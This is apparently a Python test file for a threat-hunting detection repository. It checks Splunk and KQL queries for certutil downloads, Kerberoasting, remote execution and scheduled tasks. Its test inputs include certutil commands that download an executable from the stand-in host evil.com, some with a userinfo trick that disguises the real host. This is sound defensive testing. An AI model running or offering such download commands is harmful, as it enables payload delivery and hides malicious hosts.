"""Run: python tests/test_hunts.py (also works under pytest)."""
import re
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
SPL = (ROOT / "spl/execution/lotl-certutil-web-download.spl").read_text()


def url_hosts(cmd):
    line = next(l for l in SPL.splitlines() if "rex field=cmd" in l)
    pat = re.search(r'max_match=0 "(.*)"\s*$', line).group(1).replace('\\"', '"')
    return re.findall(pat.replace("(?<url_host>", "(?P<url_host>"), cmd)


def test_plain_url():
    assert url_hosts("certutil -urlcache -f http://evil.com/a.exe a") == ["evil.com"]


def test_userinfo_does_not_hide_real_host():
    assert url_hosts("certutil -urlcache -f http://internal-ca.corp.local@evil.com/a a") == ["evil.com"]
    assert url_hosts("certutil -f http://internal-ca.corp.local:80@evil.com/a a") == ["evil.com"]


def test_kerberoast_has_no_dead_threshold():
    spl = (ROOT / "spl/credential-access/kerberoasting-rc4-tgs-requests.spl").read_text()
    assert "min_total_tgs" not in spl


def test_docs_use_current_field_names():
    assert "AppId" not in (ROOT / "kql/initial-access/suspicious-oauth-app-consent.md").read_text()
    md = (ROOT / "spl/credential-access/kerberoasting-rc4-tgs-requests.md").read_text()
    assert "1. Check if `Account_Name`" not in md and "min_total_tgs" not in md


def test_remote_exec_reads_classic_4688_fields():
    spl = (ROOT / "spl/lateral-movement/remote-exec-wmi-winrm-psexec.spl").read_text()
    parent = re.search(r"parent_proc = .*", spl).group(0)
    child = re.search(r"child_proc  = .*", spl).group(0)
    assert "Creator_Process_Name" in parent and "New_Process_Name" in child


def test_sched_task_account_exclusions_use_domain_prefix():
    kql = (ROOT / "kql/persistence/suspicious-scheduled-task-user-path.kql").read_text()
    block = re.search(r"let ExcludedAccounts = dynamic\(\[(.*?)\]\)", kql, re.S).group(1)
    names = re.findall(r'"([^"]*)"', block)
    assert names and all(n.upper().startswith("NT AUTHORITY\\\\") for n in names), names


if __name__ == "__main__":
    failed = 0
    for name, fn in list(globals().items()):
        if name.startswith("test_"):
            try:
                fn()
                print("PASS", name)
            except AssertionError:
                failed += 1
                print("FAIL", name)
    raise SystemExit(failed)
